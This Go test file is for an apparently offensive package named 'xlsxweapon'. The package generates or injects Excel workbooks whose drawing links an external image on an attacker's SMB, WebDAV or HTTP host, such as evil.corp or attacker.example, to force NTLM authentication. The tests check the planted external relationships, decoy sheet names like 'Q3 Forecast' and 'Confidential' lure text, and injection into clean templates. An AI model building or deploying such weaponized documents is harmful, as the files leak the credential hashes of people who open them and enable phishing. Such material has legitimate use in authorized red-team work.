package xlsxweapon

import (
	"archive/zip"
	"bytes"
	"io"
	"strings"
	"testing"
)

// unzip reads a produced workbook into a name->content map.
func unzip(t *testing.T, b []byte) map[string]string {
	t.Helper()
	zr, err := zip.NewReader(bytes.NewReader(b), int64(len(b)))
	if err != nil {
		t.Fatalf("produced bytes are not a valid zip: %v", err)
	}
	out := map[string]string{}
	for _, f := range zr.File {
		rc, err := f.Open()
		if err != nil {
			t.Fatalf("open %s: %v", f.Name, err)
		}
		data, _ := io.ReadAll(rc)
		rc.Close()
		out[f.Name] = string(data)
	}
	return out
}

func TestTargetFormatting(t *testing.T) {
	cases := []struct {
		mode  Mode
		host  string
		path  string
		https bool
		want  string
	}{
		{ModeSMB, "10.10.14.7", "", false, `\\10.10.14.7\share\logo.png`},
		{ModeSMB, "evil.corp", "loot/pixel.png", false, `\\evil.corp\loot\pixel.png`},
		{ModeWebDAV, "evil.corp", "cdn/x.png", false, `\\evil.corp@80\cdn\x.png`},
		{ModeWebDAV, "evil.corp", "cdn/x.png", true, `\\evil.corp@SSL@443\cdn\x.png`},
		{ModeHTTP, "evil.corp", "beacon.png", false, `http://evil.corp/beacon.png`},
		{ModeHTTP, "evil.corp", "beacon.png", true, `https://evil.corp/beacon.png`},
	}
	for _, c := range cases {
		o := Options{Mode: c.mode, Host: c.host, Path: c.path, HTTPS: c.https}
		if err := o.normalize(); err != nil {
			t.Fatalf("normalize %+v: %v", c, err)
		}
		if got := o.Target(); got != c.want {
			t.Errorf("mode=%s host=%s path=%s https=%v: got %q want %q", c.mode, c.host, c.path, c.https, got, c.want)
		}
	}
}

func TestGenerateHasExternalRelationship(t *testing.T) {
	b, err := Generate(Options{Mode: ModeSMB, Host: "10.0.0.5", Path: "share/logo.png", SheetName: "Q3 Forecast", LureText: "Confidential"})
	if err != nil {
		t.Fatalf("Generate: %v", err)
	}
	parts := unzip(t, b)

	// The forced-auth payload: external image relationship on the drawing.
	rels, ok := parts["xl/drawings/_rels/drawing1.xml.rels"]
	if !ok {
		t.Fatal("missing drawing rels part")
	}
	if !strings.Contains(rels, `TargetMode="External"`) {
		t.Errorf("relationship must be external, got: %s", rels)
	}
	if !strings.Contains(rels, `Target="\\10.0.0.5\share\logo.png"`) {
		t.Errorf("relationship target wrong: %s", rels)
	}
	if !strings.Contains(rels, `/relationships/image`) {
		t.Errorf("relationship type must be image: %s", rels)
	}

	// The drawing links (not embeds) the blip.
	if d := parts["xl/drawings/drawing1.xml"]; !strings.Contains(d, `r:link="rId1"`) {
		t.Errorf("drawing must link the external blip, got: %s", d)
	}

	// Structural sanity: the parts Excel needs to open without repair.
	for _, need := range []string{
		"[Content_Types].xml", "_rels/.rels", "xl/workbook.xml",
		"xl/_rels/workbook.xml.rels", "xl/styles.xml",
		"xl/worksheets/sheet1.xml", "xl/worksheets/_rels/sheet1.xml.rels",
		"xl/drawings/drawing1.xml",
	} {
		if _, ok := parts[need]; !ok {
			t.Errorf("missing required part %s", need)
		}
	}

	// Decoy sheet name + lure survived and are wired to the drawing.
	if wb := parts["xl/workbook.xml"]; !strings.Contains(wb, `name="Q3 Forecast"`) {
		t.Errorf("sheet name not applied: %s", wb)
	}
	if sh := parts["xl/worksheets/sheet1.xml"]; !strings.Contains(sh, "Confidential") || !strings.Contains(sh, `<drawing r:id="rId1"/>`) {
		t.Errorf("lure/drawing wiring wrong: %s", sh)
	}
	if ct := parts["[Content_Types].xml"]; !strings.Contains(ct, "/xl/drawings/drawing1.xml") {
		t.Errorf("drawing not registered in content types: %s", ct)
	}
}

func TestGenerateValidatesInput(t *testing.T) {
	if _, err := Generate(Options{Mode: ModeSMB, Host: ""}); err == nil {
		t.Error("empty host must error")
	}
	if _, err := Generate(Options{Mode: "bogus", Host: "x"}); err == nil {
		t.Error("unknown mode must error")
	}
	if _, err := Generate(Options{Mode: ModeSMB, Host: `evil\bad`}); err == nil {
		t.Error("host with backslash must error")
	}
}

// TestInjectRoundTrip weaponizes a freshly generated (drawing-free... except we
// generate WITH a drawing) — so build a bare template first, then inject.
func TestInjectIntoBareTemplate(t *testing.T) {
	tmpl := bareTemplate(t)
	out, err := Inject(tmpl, Options{Mode: ModeWebDAV, Host: "attacker.example", Path: "cdn/logo.png"})
	if err != nil {
		t.Fatalf("Inject: %v", err)
	}
	parts := unzip(t, out)
	// Original content preserved.
	if !strings.Contains(parts["xl/worksheets/sheet1.xml"], "HELLO") {
		t.Errorf("template content lost: %s", parts["xl/worksheets/sheet1.xml"])
	}
	// Drawing wired + external relationship planted.
	if !strings.Contains(parts["xl/worksheets/sheet1.xml"], `<drawing r:id="rIdWpn1"/>`) {
		t.Errorf("drawing element not injected: %s", parts["xl/worksheets/sheet1.xml"])
	}
	relsPresent := false
	for name, body := range parts {
		if strings.HasPrefix(name, "xl/drawings/_rels/drawing") && strings.Contains(body, `TargetMode="External"`) {
			if strings.Contains(body, `\\attacker.example@80\cdn\logo.png`) {
				relsPresent = true
			}
		}
	}
	if !relsPresent {
		t.Error("external forced-auth relationship not planted by Inject")
	}
	if !strings.Contains(parts["[Content_Types].xml"], "/xl/drawings/drawing1.xml") {
		t.Errorf("content types not patched: %s", parts["[Content_Types].xml"])
	}
}

func TestInjectRejectsExistingDrawing(t *testing.T) {
	// A workbook produced by Generate already carries a drawing → must be rejected.
	wb, err := Generate(Options{Mode: ModeSMB, Host: "1.2.3.4"})
	if err != nil {
		t.Fatalf("Generate: %v", err)
	}
	if _, err := Inject(wb, Options{Mode: ModeSMB, Host: "5.6.7.8"}); err == nil {
		t.Error("injecting into a workbook that already has a drawing must error")
	}
}

// bareTemplate builds a minimal, drawing-free workbook to exercise Inject.
func bareTemplate(t *testing.T) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	put := func(n, b string) {
		w, _ := zw.Create(n)
		w.Write([]byte(b))
	}
	put("[Content_Types].xml", contentTypesNoDrawing)
	put("_rels/.rels", rootRelsXML)
	put("xl/workbook.xml", workbookXML("Sheet1"))
	put("xl/_rels/workbook.xml.rels", workbookRelsXML)
	put("xl/styles.xml", stylesXML)
	put("xl/worksheets/sheet1.xml", xmlHeader+
		`<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">`+
		`<sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>HELLO</t></is></c></row></sheetData>`+
		`</worksheet>`)
	zw.Close()
	return buf.Bytes()
}

const contentTypesNoDrawing = xmlHeader +
	`<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">` +
	`<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>` +
	`<Default Extension="xml" ContentType="application/xml"/>` +
	`<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>` +
	`<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>` +
	`<Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>` +
	`</Types>`
